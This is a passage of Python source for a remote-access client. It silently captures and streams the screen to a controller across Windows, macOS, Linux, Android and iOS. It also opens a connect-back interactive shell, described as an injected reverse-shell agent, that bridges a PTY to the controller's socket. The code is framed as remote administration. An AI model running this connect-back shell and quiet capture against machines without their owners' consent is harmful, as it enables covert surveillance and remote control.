                 '/org/gnome/Shell/Screenshot', '--method',
                 'org.gnome.Shell.Screenshot.Screenshot', 'true', 'false',
                 path],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=15)
            if proc.returncode != 0:
                detail = proc.stderr.decode('utf-8', 'replace').strip()
                raise RuntimeError(detail.splitlines()[-1] if detail else
                                   'exit status {}'.format(proc.returncode))
            out = proc.stdout.decode('utf-8', 'replace').strip()
            if not out.startswith('(true'):
                raise RuntimeError('refused: {}'.format(out[:160] or 'no reply'))
            if not os.path.exists(path):
                raise RuntimeError('GNOME Shell reported success but wrote '
                                   'no screenshot file')
            info = os.lstat(path)
            if not stat.S_ISREG(info.st_mode):
                raise RuntimeError('capture did not produce a regular file')
            if info.st_size <= 0 or info.st_size > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture produced an invalid file size')
            with open(path, 'rb') as f:
                data = f.read(MAX_CAPTURE_BYTES + 1)
            if len(data) > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture file is too large')
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)
        return _load(data)

    # WAYLAND_DISPLAY is the socket a client can actually use. XDG_SESSION_TYPE
    # can survive into an SSH/headless shell (inherited from a desktop login)
    # while the socket is absent; trusting it made a server client wait 25 s
    # for a portal that cannot answer. environment_report() uses the same rule.
    wayland = sys.platform.startswith('linux') and bool(
        os.environ.get('WAYLAND_DISPLAY'))
    desktop = os.environ.get('XDG_CURRENT_DESKTOP', '').lower()

    # name -> (command line, how the picture comes back)
    helpers = {
        # -c asks wlroots for the pointer, but Hyprland's screencopy ignores
        # it, so the client must not rely on it; _CAPTURE_HAS_CURSOR stays
        # False for grim and the pointer is drawn from hyprctl's position.
        'grim': (['grim', '-c', '-t', 'jpeg', '-'], from_stdout),    # wlroots Wayland (Hyprland/Sway)
        # -p / --pointer draws the pointer into Spectacle's own capture (the
        # option GNOME's portal lacks), so no extra overlay is needed.
        'spectacle': (['spectacle', '-b', '-n', '-f', '-p', '-o'], from_file),    # KDE Plasma
        'portal': (None, None),       # XDG portal (GNOME Wayland and a generic fallback)
        'gnome_shell': (None, None),  # pre-41 GNOME Shell API
        'magick': (_imagemagick_command() or
                   ['import', '-window', 'root', 'png:-'], from_stdout),    # ImageMagick (X11)
        'scrot': (['scrot', '-o'], from_file),                       # X11, silent
        'maim': (['maim'], from_file),                               # X11, silent
    }
    # tools whose Wayland output would be XWayland's (blank) root window
    x11_tools = {'Pillow', 'pyautogui', 'magick', 'scrot', 'maim'}

    def capture(name):
        global _CAPTURE_HAS_CURSOR
        _CAPTURE_HAS_CURSOR = False
        if name == 'Pillow':
            from PIL import ImageGrab
            if sys.platform == 'win32':
                try:
                    # Streams use the cheaper capture (layered-window capture
                    # adds a per-window pass and made large displays sluggish).
                    # One-shot screenshots still include layered windows.
                    # A single-monitor VM must not pay for all_screens either.
                    if fast:
                        try:
                            import ctypes
                            monitors = ctypes.windll.user32.GetSystemMetrics(80)  # SM_CMONITORS
                        except Exception:
                            monitors = 1
                        if monitors > 1:
                            img = ImageGrab.grab(all_screens=True)
                        else:
                            img = ImageGrab.grab()
                    else:
                        img = ImageGrab.grab(all_screens=True,
                                             include_layered_windows=True)
                except TypeError:       # Pillow < 6.2 has no such options
                    img = ImageGrab.grab()
            else:
                img = ImageGrab.grab()
            img = img.convert('RGB')
        elif name == 'pyautogui':
            import pyautogui    # NOTE: may sys.exit() on Linux without tkinter
            img = pyautogui.screenshot().convert('RGB')
        elif name == 'screencapture':
            img = from_screencapture()
            _CAPTURE_HAS_CURSOR = True
            return img
        elif name == 'android':
            return from_android()
        elif name == 'portal':
            # Serialize portal captures: KDE writes a second-resolution file
            # name, so two concurrent frames could otherwise overwrite the
            # file between the reply and the read.  The non-interactive
            # portal path is silent; unlike Spectacle -p it does not reliably
            # include the pointer, so _CAPTURE_HAS_CURSOR stays False and the
            # live pointer is painted from the compositor/OS position.
            with _PORTAL_CAPTURE_LOCK:
                img = from_portal()
            return img
        elif name == 'gnome_shell':
            img = from_gnome_shell()
            _CAPTURE_HAS_CURSOR = True
            return img
        else:
            cmd, grab = helpers[name]
            img = grab(cmd)
            if name == 'spectacle':
                _CAPTURE_HAS_CURSOR = True
        if wayland and name in x11_tools:
            lo, hi = img.convert('L').getextrema()
            if lo == hi:             # flat picture: not a real capture
                raise RuntimeError('empty XWayland picture (solid colour)')
        return img

    linux = sys.platform.startswith('linux')
    if is_android():
        order = ['android']             # root screencap, or a clear error
    elif is_ios():
        order = ['screencapture', 'Pillow']     # only a jailbreak has a capture tool
    elif is_macos():
        order = ['Pillow', 'screencapture', 'pyautogui']
    elif wayland:
        # Wayland: only the desktop's own helpers can see the real screen.
        # X11 tools (Pillow/pyautogui/magick/scrot/maim) can only capture
        # XWayland's root window - a black or half-empty picture - so they are
        # not tried here at all: a clear error with instructions is better
        # than a screenshot that silently shows the wrong thing.
        if 'kde' in desktop or 'plasma' in desktop:
            order = ['portal', 'spectacle', 'grim']
        elif 'gnome' in desktop:
            order = ['portal', 'gnome_shell', 'grim']
        else:                        # Hyprland, Sway, ...
            order = ['grim', 'spectacle', 'portal', 'gnome_shell']
    elif linux:
        # X11: Pillow first again (instant and silent, exactly like before);
        # only quiet tools follow - none of them can open a window.
        order = ['Pillow', 'pyautogui', 'magick', 'scrot', 'maim']
    else:
        # Windows: Pillow, with pyautogui as the only backup
        order = ['Pillow', 'pyautogui']
    order = list(dict.fromkeys(order))

    errors = []
    for name in order:
        try:
            return capture(name)
        except BaseException as e:
            if isinstance(e, FileNotFoundError):
                detail = 'not installed (not found in PATH)'
            else:
                detail = str(e)
            errors.append('{}: {}'.format(name, detail))

    if is_android():
        hint = ('Android: screen capture needs root (su + /system/bin/screencap); '
                'stock Android blocks it. Install Pillow for conversion with '
                'pkg install python-pillow.')
    elif is_ios():
        hint = ('iOS: stock iOS does not allow screen capture from a Python app. '
                'Only a jailbroken device with a screencapture tool can do it.')
    elif is_macos():
        hint = ('macOS: python3 -m pip install --break-system-packages --user pillow; '
                'grant Screen & System Audio Recording permission to your terminal '
                'in System Settings > Privacy & Security, then restart it. The '
                'built-in screencapture command is a fallback.')
    elif not gui_session_available():
        hint = ('Headless Linux session (no DISPLAY / WAYLAND_DISPLAY): this is '
                'normal on Ubuntu Server / RHEL Server. Commands, upload/download '
                'and the interactive shell work; screenshots and screen sharing '
                'need a real desktop session.')
    elif wayland:
        hint = ('Wayland: install the desktop helper (grim on Hyprland/Sway, '
                'kde-spectacle on KDE) or enable the desktop portal; on GNOME '
                'install python3-gi (Debian/Ubuntu) or python3-gobject (Fedora). '
                'X11 tools only see XWayland and cannot capture the real screen.')
    elif linux:
        hint = ('Linux X11: sudo apt install python3-pil (Debian/Ubuntu), '
                'sudo dnf install python3-pillow (Fedora; RHEL needs EPEL), '
                'sudo pacman -S python-pillow (Arch); scrot or ImageMagick '
                'also work.')
    else:
        hint = 'Windows: py -m pip install pillow.'
    raise CaptureError('no screen capture available ({}). {}'.format(
        ' | '.join(errors), hint), errors)


# Per-frame credit.  The controller acknowledges each frame it has consumed;
# the stream worker then captures the *next* frame only when credit is free.
# Without this a slow tunnel buffers several seconds of old pictures.
# Every link has its own window, so a stalled viewer on one controller can
# never freeze a share on another; these module names are the default-state
# aliases kept for direct/unit calls.
FRAME_ACK_LOCK = _DEFAULT_STATE.frame_ack_lock
FRAME_ACK_COND = _DEFAULT_STATE.frame_ack_cond
FRAME_ACK = _DEFAULT_STATE.frame_ack
LINK_FEATURES = _DEFAULT_STATE.link_features


def _set_link_features(ack, state=None):
    """Remember what the controller negotiated in hello_ack."""
    state = _state_or_default(state)
    enabled = bool(isinstance(ack, dict) and ack.get('frame_ack'))
    state.link_features['frame_ack'] = enabled


def _stream_ack_begin(req_id, state=None, token=None):
    """Start credit tracking for one stream. True = frames are acknowledged."""
    state = _state_or_default(state)
    use_ack = bool(state.link_features.get('frame_ack')) and req_id is not None
    with state.frame_ack_cond:
        state.frame_ack.update(active=use_ack, id=req_id, sent=0, acked=0,
                               token=token)
        state.frame_ack_cond.notify_all()
    return use_ack


def _stream_ack_end(req_id, state=None, token=None):
    state = _state_or_default(state)
    with state.frame_ack_cond:
        if state.frame_ack.get('id') != req_id:
            return
        # A slow stream that was stopped but has not noticed yet must not
        # clear the credit window of the *new* stream on a reconnected link,
        # even when the controller reused the same request id.
        if token is not None and state.frame_ack.get('token') is not token:
            return
        state.frame_ack.update(active=False, sent=0, acked=0, token=None)
        state.frame_ack_cond.notify_all()


def _note_frame_ack(msg, state=None):
    """Consume one frame_ack from the controller (called by the reader loop)."""
    state = _state_or_default(state)
    rid = msg.get('id')
    try:
        seq = int(msg.get('seq'))
    except (TypeError, ValueError):
        return
    with state.frame_ack_cond:
        if not state.frame_ack.get('active') or state.frame_ack.get('id') != rid:
            return                  # late ack from an older share
        # The controller counts frames itself.  Never let a malformed or stale
        # value grant more credit than frames actually sent.
        seq = min(seq, state.frame_ack['sent'])
        if seq > state.frame_ack['acked']:
            state.frame_ack['acked'] = seq
            state.frame_ack_cond.notify_all()


def _note_frame_sent(state=None):
    state = _state_or_default(state)
    with state.frame_ack_cond:
        state.frame_ack['sent'] += 1


def _wait_frame_credit(stop_event, state=None):
    """Wait until another frame may be sent.

    Returns 'ok', 'stop' or 'timeout'.  A controller that advertised acks but
    stopped sending them (very old build, broken tunnel) must not freeze the
    share: after FRAME_ACK_STALL seconds the worker falls back to paced sending.
    """
    state = _state_or_default(state)
    deadline = time.monotonic() + FRAME_ACK_STALL
    while True:
        if stop_event is not None and stop_event.is_set():
            return 'stop'
        with state.frame_ack_cond:
            if not state.frame_ack.get('active'):
                return 'timeout'
            if state.frame_ack['sent'] < state.frame_ack['acked'] + FRAME_ACK_WINDOW:
                return 'ok'
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                # Stop expecting acks for the rest of this share; keep video
                # flowing rather than showing a frozen screen.
                state.frame_ack['active'] = False
                return 'timeout'
            state.frame_ack_cond.wait(min(0.1, remaining))


def _sleep_until(deadline, stop_event):
    """Sleep to an absolute monotonic deadline, waking instantly for Stop.

    A screenshot-render interval can be minutes long.  The old 50 ms poll was
    pure waste at that scale, so a real ``Event.wait()`` blocks once (a futex,
    no CPU) and is still woken the moment Ctrl+Z/Ctrl+B sets the stop event.
    The 12 fps share path behaves the same, with a tighter stop latency."""
    while True:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            return True
        if stop_event is None:
            time.sleep(remaining)
            return True
        if stop_event.wait(remaining):
            return False


def _send_frame(conn, jpeg):
    """Write one JPEG frame ('\\x01' marks it as a frame, not JSON).

    The length prefix/marker and the JPEG go out as two bounded views under
    this link's send lock, so no other sender can interleave and a large frame
    is not copied just to prepend five bytes.  If the peer stops reading, the
    worker shuts the whole socket down instead of letting the main loop append
    a JSON reply to a half-written frame."""
    head = (len(jpeg) + 1).to_bytes(4, 'big') + b'\x01'
    lock = getattr(getattr(conn, 'state', None), 'send_lock', SEND_LOCK)
    with lock:
        _send_chunked(conn, head)
        _send_chunked(conn, jpeg)


def _stream_interval(fps, interval):
    """Turn a request's pacing into seconds between frames.

    ``interval`` (screenshot-render) is a number of seconds and wins when it
    is valid.  The legacy ``fps`` value keeps its exact old meaning (1..60
    frames per second), so a normal screen share cannot change behaviour.
    None/invalid/garbage means "use the default share pace"."""
    if interval is not None:
        try:
            value = float(interval)
        except (TypeError, ValueError):
            value = 0.0
        if value > 0:
            return max(SCREENSHOT_RENDER_MIN_INTERVAL,
                       min(value, SCREENSHOT_RENDER_MAX_INTERVAL))
    if fps:
        try:
            value = float(fps)                  # "2.5" is valid, not just "2"
            return 1.0 / max(1.0, min(value, 60.0))
        except (TypeError, ValueError):
            return None
    return None


def _render_interval(value):
    """Validate a screenshot_render request's interval (seconds).

    A missing / non-numeric / zero / negative / NaN value becomes the 1 s
    default and is clamped to 0.5..3600 s.  This keeps the request in render
    mode and paced even if it was hand-written or came from an older
    controller; it can never become a 12 fps share or a 0-interval loop."""
    try:
        seconds = float(value)
    except (TypeError, ValueError):
        return 1.0
    if not (seconds > 0):           # also rejects NaN
        return 1.0
    return max(SCREENSHOT_RENDER_MIN_INTERVAL,
               min(seconds, SCREENSHOT_RENDER_MAX_INTERVAL))


def stream_screen(conn, fps=None, stop_event=None, req_id=None, interval=None):
    """Capture this machine's screen and stream it to the controller as JPEG
    frames until stop_event is set or the connection breaks.

    This runs in its own thread, so the controller can keep sending commands
    while the screen is shared (that is what its Ctrl+B/'jobs' feature is for).
    The final message carries the id of the request that started the stream,
    so the controller knows exactly which operation ended.

    ``interval`` is the screenshot-render mode: one silent picture every N
    seconds (clamped to 0.5..3600).  Everything else - JPEG frames, acks,
    pacing, adaptive quality - is the same pipeline as a live share."""
    render_mode = interval is not None
    interval = _stream_interval(fps, interval)

    failed = False
    last_size = None
    # Large frames on a limited tunnel used to make motion crawl.  Start at
    # the normal size/quality, then step down when this link is slow; recover
    # gradually when it is fast.  With acknowledgements the credit wait is
    # real backpressure, so it counts as load too.
    sizes = [SCREEN_SIZE, (854, 480), (768, 432), (640, 360)]
    size_index = 0
    quality = SCREEN_JPEG_QUALITY
    slow_frames = 0
    fast_frames = 0
    # A share never floods the tunnel by default.  Before this, no fps meant
    # "send as fast as the screen can be encoded", which filled every queue
    # between the client and the browser with stale frames.
    target_interval = interval if interval else 1.0 / SCREEN_DEFAULT_FPS
    slow_threshold = max(0.12, target_interval * 0.8)
    # Credit/ack tracking belongs to this controller link, not the process:
    # two controllers may share screens at the same time.
    link = getattr(conn, 'state', None)
    ack_token = object()
    use_ack = _stream_ack_begin(req_id, state=link, token=ack_token)
    try:
        while stop_event is None or not stop_event.is_set():
            # Monotonic time: _sleep_until/_wait_frame_credit use monotonic
            # deadlines, and a wall-clock jump must not stall the share.
            start = time.monotonic()
            credit_wait = 0.0
            if use_ack:
                decision = _wait_frame_credit(stop_event, state=link)
                if decision == 'stop':
                    break
                if decision == 'timeout':
                    use_ack = False
                else:
                    credit_wait = time.monotonic() - start
            try:
                # Sample the pointer before a slow grab so the arrow belongs to
                # this frame rather than jumping ahead while the capture runs.
                pointer = None
                if last_size is not None:
                    pointer = _cursor_hotspot(last_size)
                img = grab_screen(fast=True)
                img = _fit_screen(img, sizes[size_index])
                if pointer is not None and last_size:
                    pointer = (pointer[0] * img.width / float(last_size[0]),
                               pointer[1] * img.height / float(last_size[1]))
                img = _draw_cursor_overlay(img, pointer)
                last_size = img.size
                buf = io.BytesIO()
                img.save(buf, 'JPEG', quality=quality)
            except Exception as e:
                try:
                    send_msg(conn, {'type': 'error', 'id': req_id,
                                    'data': 'screenshot failed: {}'.format(e),
                                    'diag': _capture_diag(e)})
                except OSError:
                    pass
                failed = True
                break

            send_start = time.monotonic()
            if use_ack:
                # Count before writing: the controller can acknowledge the
                # frame before this thread resumes, and an ack for an unseen
                # sequence number must still be accepted.
                _note_frame_sent(state=link)
            _send_frame(conn, buf.getvalue())             # OSError -> reconnect
            send_elapsed = time.monotonic() - send_start
            load = max(send_elapsed, credit_wait) if use_ack else send_elapsed
            if load > slow_threshold:
                fast_frames = 0
                slow_frames += 1
                if slow_frames >= 2:
                    slow_frames = 0
                    if quality > 50:
                        quality = max(50, quality - 6)
                    elif size_index + 1 < len(sizes):
                        size_index += 1
            elif load < min(0.08, slow_threshold * 0.55):
                slow_frames = 0
                fast_frames += 1
                if fast_frames >= 12:
                    fast_frames = 0
                    if quality < SCREEN_JPEG_QUALITY:
                        quality = min(SCREEN_JPEG_QUALITY, quality + 3)
                    elif size_index > 0:
                        size_index -= 1

            # Always pace to the requested/default rate.  If capture or the
            # link already took longer, this is a no-op.
            if not _sleep_until(start + target_interval, stop_event):
                break
    finally:
        _stream_ack_end(req_id, state=link, token=ack_token)

    if not failed:
        note = ('[client] screenshot render stopped' if render_mode
                else '[client] screen share stopped')
        try:
            send_msg(conn, {'type': 'output', 'id': req_id, 'data': note})
        except OSError:
            pass


STREAM_LOCK = _DEFAULT_STATE.stream_lock
STREAM = _DEFAULT_STATE.stream


def stream_running(state=None):
    state = _state_or_default(state)
    with state.stream_lock:
        thread = state.stream['thread']
        return thread is not None and thread.is_alive()


def stop_stream(wait=1.5, state=None):
    """Ask this link's running screen share to finish (it sends the closing
    message).  Returns False when nothing was streaming."""
    state = _state_or_default(state)
    with state.stream_lock:
        stop_event = state.stream['stop']
        thread = state.stream['thread']
    if stop_event is None:
        return False
    stop_event.set()
    if (thread is not None and thread.ident is not None
            and thread is not threading.current_thread()):
        thread.join(wait)               # give it a moment to send the closing note
    return True


def _stream_worker(conn, fps, stop_event, req_id, interval=None):
    """Thread body for one screen share or one screenshot-render stream."""
    state = getattr(conn, 'state', None) or _DEFAULT_STATE
    try:
        stream_screen(conn, fps, stop_event, req_id, interval=interval)
    except Exception as e:
        print('[!] screen share stopped: {}'.format(e))
        # A frame/JSON write can fail after a partial payload. The control
        # socket is now out of sync; shut it down so the main loop reconnects
        # instead of reading a "header" from the next reply.
        try:
            conn.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
    finally:
        with state.stream_lock:
            if state.stream['thread'] is threading.current_thread():
                state.stream['thread'] = None
                state.stream['stop'] = None
                state.stream['id'] = None


def take_screenshot(conn, req_id=None):
    """Send one full-resolution screenshot as a JPEG image."""
    try:
        img = grab_screen()
        img = _draw_cursor_overlay(img)
        buf = io.BytesIO()
        img.save(buf, 'JPEG', quality=SCREENSHOT_JPEG_QUALITY)
    except Exception as e:
        send_msg(conn, {'type': 'error', 'id': req_id,
                        'data': 'screenshot failed: {}'.format(e),
                        'diag': _capture_diag(e)})
        return
    send_msg(conn, {'type': 'image', 'id': req_id, 'name': 'screenshot.jpg',
                    'data': base64.b64encode(buf.getvalue()).decode('ascii')})


# ---------------------------------------------------------------------------
# Interactive shell ("shell" command): reverse_shell.py's agent injected
# here. When the controller asks for a shell, it opens a fresh port and we
# connect back to it and bridge a real PTY (Unix) or winpty (Windows) until
# the session ends. The main command connection keeps working meanwhile.
# ---------------------------------------------------------------------------

SHELL_CONNECT_TIMEOUT = 25      # public tunnels may need a slower second connection
SHELL_HANDSHAKE_TIMEOUT = 20    # seconds to wait for the terminal-size handshake
SHELL_BUSY = _DEFAULT_STATE.shell_busy    # one interactive shell per link
SHELL_SOCK = _DEFAULT_STATE.shell_sock    # current shell socket, so reconnect/exit can stop it
SHELL_THREAD = _DEFAULT_STATE.shell_thread  # its worker thread
SHELL_CANCEL = _DEFAULT_STATE.shell_cancel  # stop_shell() also cancels a connect
SHELL_LOCK = _DEFAULT_STATE.shell_lock


def stop_shell(wait=1.0, state=None):
    """Stop this link's interactive shell.

    Without this, the old shell could keep its busy lock forever and the next
    'shell' request after a reconnect was refused as 'already running'. The
    cancellation event also covers the connect/handshake window, before
    shell_sock has been assigned."""
    state = _state_or_default(state)
    with state.shell_lock:
        sock, thread = state.shell_sock[0], state.shell_thread[0]
        active = sock is not None or thread is not None
        if active:
            state.shell_cancel.set()
    if not active:
        return False
    if sock is not None:
        try:
            sock.shutdown(socket.SHUT_RDWR)     # wakes select()/recv in the bridge
        except OSError:
            pass
        try:
            sock.close()
        except OSError:
            pass
    if (thread is not None and thread.ident is not None
            and thread is not threading.current_thread()):
        thread.join(wait)
    return True


def _recv_exact(sock, n):
    """Read exactly n bytes from a socket (shell handshake)."""
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError('peer closed during handshake')
        buf += chunk
    return buf


def _connect_shell(host, port, scheme='auto', token=None, state=None):
    """Connect to the same public endpoint as the control link.

    Raw TCP/TLS uses a second CMON2 handshake; HTTP/HTTPS/WebSocket uses
    /shell.  The shell token from the control message authenticates the
    channel even when a tunnel makes every connection look like 127.0.0.1.
    """
    state = _state_or_default(state)
    deadline = time.time() + SHELL_CONNECT_TIMEOUT
    last_error = None
    while True:
        if state.shell_cancel.is_set():
            raise OSError('shell cancelled')
        try:
            sock, _family, _variant = _open_controller_connection(
                host, port, scheme, role='shell', token=token, state=state)
        except Exception as e:
            last_error = e
            if state.shell_cancel.is_set():
                raise OSError('shell cancelled')
            if time.time() >= deadline:
                raise OSError('could not open the shell channel: {}'.format(last_error))
            time.sleep(0.25)
            continue
        if state.shell_cancel.is_set():
            try:
                sock.close()
            except OSError:
                pass
            raise OSError('shell cancelled')
        sock.settimeout(None)
        try:
            _tune_socket(sock)
        except OSError:
            pass
        try:
            sock.set_inheritable(False)     # never leak into the shell child
        except (AttributeError, OSError):
            pass
        return sock


def _pty_write_all(fd, data, timeout=5.0):
    """Write to a non-blocking PTY master, giving up if the shell stops reading.

    A big paste while the foreground job does not read stdin used to block this
    thread (and the whole shell bridge) forever. Dropping the rest after a few
    seconds keeps Ctrl+] and the reconnect path responsive.
    Returns True when every byte was written."""
    view = memoryview(data)
    deadline = time.time() + timeout
    while view:
        try:
            count = os.write(fd, view)
        except BlockingIOError:
            if time.time() >= deadline:
                return False
            select.select([], [fd], [], 0.05)
            continue
        view = view[count:]
    return True


def _signal_pty_group(pid, sig):
    """Signal the shell's whole session (children included) when possible."""
    try:
        os.killpg(pid, sig)             # pty.fork() made pid a session leader
        return True
    except ProcessLookupError:
        return False
    except OSError:
        try:
            os.kill(pid, sig)
            return True
        except OSError:
            return False


def _reap_pty_child(pid, grace=2.0):
    """Stop and reap a PTY shell without ever blocking the client forever.

    The old code did a blocking waitpid(): a shell that ignored SIGTERM (or a
    stopped child) could hang the shell thread, and with it SHELL_BUSY, until
    the whole client was killed. Now: SIGHUP, a bounded WNOHANG wait, then
    SIGKILL, then one more short bounded wait."""
    deadline = time.time() + grace
    for sig in (signal.SIGHUP, signal.SIGKILL):
        _signal_pty_group(pid, sig)
        while time.time() < deadline:
            try:
                done, _ = os.waitpid(pid, os.WNOHANG)
            except ChildProcessError:
                return
            except OSError:
                return
            if done:
                return
            time.sleep(0.05)
        deadline = time.time() + 1.0


def _shell_pipe(sock, rows, cols):
    """Line-oriented shell fallback for systems without a usable PTY (iOS,
    locked-down sandboxes, a missing /dev/ptmx).

    The controller's terminal is raw, so Enter arrives as a bare '\\r'.  A
    shell reading from a *pipe* (not a terminal) does not strip '\\r' - it
    would try to execute "cmd\\r" and answer "command not found: ^M", which
    is exactly the macOS bug.  Every submitted line is therefore echoed
    locally and forwarded with a single trailing '\\n' and no '\\r'."""
    import subprocess
    shell = _shell_executable() or os.environ.get('SHELL') or '/bin/sh'
    if not os.path.exists(shell):
        shell = '/bin/sh'
    popen_kwargs = {}
    if os.name != 'nt':
        # Own session -> Ctrl+C can hit the shell's group without ever
        # touching the client process itself.
        popen_kwargs['start_new_session'] = True
    try:
        proc = subprocess.Popen(
            [shell, '-i'], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, bufsize=0, env=_shell_child_env(),
            **popen_kwargs)
    except OSError as exc:
        _shell_notice(sock, 'could not start {}: {}'.format(shell, exc))
        return
    proc_stdin = proc.stdin
    proc_stdout = proc.stdout
    line = []
    last_was_cr = False
    try:
        while True:
            try:
                readable, _w, _x = select.select([sock, proc_stdout], [], [],
                                                 0.2)
            except (OSError, ValueError):
                break
            if proc_stdout in readable:
                try:
                    data = os.read(proc_stdout.fileno(), 65536)
                except (OSError, ValueError):
                    data = b''
                if not data:
                    break                       # the shell exited
                if not _send_shell_output(sock, data):
                    break                       # the controller is gone
                continue
            if sock not in readable:
                if _shell_pipe_dead(proc):
                    break
                continue
            try:
                data = sock.recv(65536)
            except OSError:
                break
            if not data:
                break
            for value in data:
                char = bytes((value,))
                if char in (b'\r', b'\n'):
                    if char == b'\n' and last_was_cr:
                        last_was_cr = False     # CRLF counts as one Enter
                        continue
                    last_was_cr = (char == b'\r')
                    command = b''.join(line)
                    line = []
                    if not _send_shell_output(sock, b'\r\n'):
                        break
                    try:
                        proc_stdin.write(command + b'\n')
                        proc_stdin.flush()
                    except (OSError, ValueError):
                        break
                    continue
                last_was_cr = False
                if char in (b'\x7f', b'\b'):
                    if line:
                        line.pop()
                        _send_shell_output(sock, b'\b \b')
                    continue
                if char == b'\x03':             # Ctrl+C
                    line = []
                    _send_shell_output(sock, b'^C\r\n')
                    if os.name != 'nt':
                        try:
                            os.killpg(proc.pid, signal.SIGINT)
                        except (OSError, AttributeError):
                            pass
                    continue
                if char == b'\x04':             # Ctrl+D
                    if line:
                        command = b''.join(line)
                        line = []
                        _send_shell_output(sock, b'\r\n')
                        try:
                            proc_stdin.write(command + b'\n')
                            proc_stdin.flush()
                        except (OSError, ValueError):
                            break
                    else:
                        try:
                            proc_stdin.close()
                        except (OSError, ValueError):
                            pass
                    continue
                if value < 0x20 and char != b'\t':
                    continue                    # other control bytes: ignore
                line.append(char)
                _send_shell_output(sock, char)
    finally:
        try:
            proc_stdin.close()
        except (OSError, ValueError):
            pass
        if os.name != 'nt':
            for sig in (signal.SIGHUP, signal.SIGKILL):
                try:
                    os.killpg(proc.pid, sig)
                except (OSError, AttributeError):
                    break
                try:
                    proc.wait(timeout=1.0)
                    break
                except Exception:
                    pass
        else:
            try:
                proc.kill()
            except OSError:
                pass
            try:
                proc.wait(timeout=1.0)
            except Exception:
                pass


def _shell_pipe_dead(proc):
    """True once the fallback shell process has clearly exited."""
    return proc.poll() is not None


def _shell_unix(sock, rows, cols):
    """Bridge a real interactive shell (PTY) to the controller's socket."""
    try:
        import fcntl
        import pty
        import signal
        import termios

        pid, master_fd = pty.fork()
    except Exception as exc:
        # iOS and locked-down sandboxes have no usable PTY.  Degrade to the
        # line-oriented bridge instead of killing the whole shell session
        # (the old code let the error escape and 'shell' just died there).
        _shell_notice(sock, 'no usable PTY here ({}); running a line-oriented '
                            'shell'.format(exc))
        return _shell_pipe(sock, rows, cols)
    if pid == 0:
        # Child: drop the socket, make the PTY a sane terminal, exec a shell.
        try:
            os.close(sock.fileno())
        except OSError:
            pass
        try:
            attrs = termios.tcgetattr(0)
            attrs[0] |= termios.ICRNL
            attrs[3] |= termios.ICANON | termios.ECHO | termios.ISIG
            termios.tcsetattr(0, termios.TCSANOW, attrs)
        except Exception:
            pass
        # The controller is a plain text bridge, not a real terminal: it does
        # not answer ZLE/readline feature queries (kitty keyboard, OSC 11,
        # XTGETTCAP), so bash/zsh with TERM=xterm-* sat waiting for replies and
        # never processed a single command. A dumb terminal always works; the
        # shell still gets a prompt, echo, backspace and job control.
        os.environ['TERM'] = 'dumb'
        os.environ.pop('COLORTERM', None)
        # Interactive Python helpers (input(), print(prompt, end='')) flush
        # their prompt even when a Windows pipe fallback makes stdout a pipe.
        os.environ['PYTHONUNBUFFERED'] = '1'
        os.environ.setdefault('PYTHONIOENCODING', 'utf-8')
        shell = _shell_executable() or os.environ.get('SHELL') or '/bin/bash'
        if not os.path.exists(shell):
            shell = '/bin/bash' if os.path.exists('/bin/bash') else '/bin/sh'
        try:
            os.execvp(shell, [shell, '-i'])
        except OSError:
            # Last resort, and never return into the client's code from this
            # forked child (that would duplicate the whole process).
            try:
                os.execvp('/bin/sh', ['/bin/sh', '-i'])
            except OSError:
                pass
        os._exit(1)

    if rows > 0 and cols > 0:
        try:
            fcntl.ioctl(master_fd, termios.TIOCSWINSZ,
                        struct.pack('HHHH', rows, cols, 0, 0))
        except OSError:
            pass
    try:
        os.set_blocking(master_fd, False)
    except (AttributeError, OSError):
        try:
            flags = fcntl.fcntl(master_fd, fcntl.F_GETFL)
            fcntl.fcntl(master_fd, fcntl.F_SETFL, flags | os.O_NONBLOCK)
        except OSError:
            pass

    try:
        shell_gone = False
        shell_gone_at = 0.0
        while True:
            # A background job (`sleep 30 &`) keeps the PTY slave open after
            # the shell itself exits, so read() never reaches EIO and the
            # controller's shell looked hung until that job finished. Reap the
            # shell separately, then drain the last output and stop promptly.
            if not shell_gone:
                try:
                    shell_done, _ = os.waitpid(pid, os.WNOHANG)
                except ChildProcessError:
                    shell_done = pid
                except OSError:
                    shell_done = 0
                if shell_done:
                    shell_gone = True
                    shell_gone_at = time.time()
            # Never wait forever here: when a disowned/background child keeps
            # the PTY slave open, the shell can exit without producing any
            # further output, so select() would never wake and waitpid() would
            # never see the zombie. A short poll notices the exit promptly.
            if _socket_pending(sock) > 0:
                readable = [sock]
            else:
                readable, _, _ = select.select([sock, master_fd], [], [],
                                               0.05 if shell_gone else 0.2)
            if shell_gone and (not readable
                               or time.time() - shell_gone_at > 0.25):
                break
            if sock in readable and not shell_gone:
                data = sock.recv(65536)
                if not data:
                    break
                try:
                    if not _pty_write_all(master_fd, data):
                        if not _send_shell_output(
                                sock, b'\r\n[client] shell input dropped: '
                                      b'the shell is not reading\r\n'):
                            break
                except OSError:
                    break               # shell exited, PTY master closed
            if master_fd in readable:
                try:
                    data = os.read(master_fd, 65536)
                except BlockingIOError:
                    continue
                except OSError as e:
                    if e.errno == errno.EIO:
                        break           # Linux: EIO == EOF when the slave closes
                    raise
                if not data:
                    break
                if not _send_shell_output(sock, data):
                    break
    finally:
        try:
            os.close(master_fd)         # closing first makes the shell see EOF/HUP
        except OSError:
            pass
        _reap_pty_child(pid)            # bounded: never blocks forever on a stuck shell


def _shell_child_env():
    """Environment for the target shell and interactive programs."""
    env = dict(os.environ)
    env['PYTHONUNBUFFERED'] = '1'
    env.setdefault('PYTHONIOENCODING', 'utf-8')
    return env


def _shell_notice(sock, text):
    """Show a diagnostic line on the controller side of the shell channel.

    A Windows client is often started hidden (pythonw / a service).  Printing
    a fallback warning only to the client's own console made every Windows
    shell problem invisible.  The shell channel is raw terminal data, so a
    short CRLF-terminated notice is safe and appears above the shell prompt.
    """
    _send_shell_output(
        sock, ('\r\n[client] {}\r\n'.format(text)).encode('utf-8', 'replace'))


# A tiny, persistent helper that lives in the *pseudoconsole's* console and
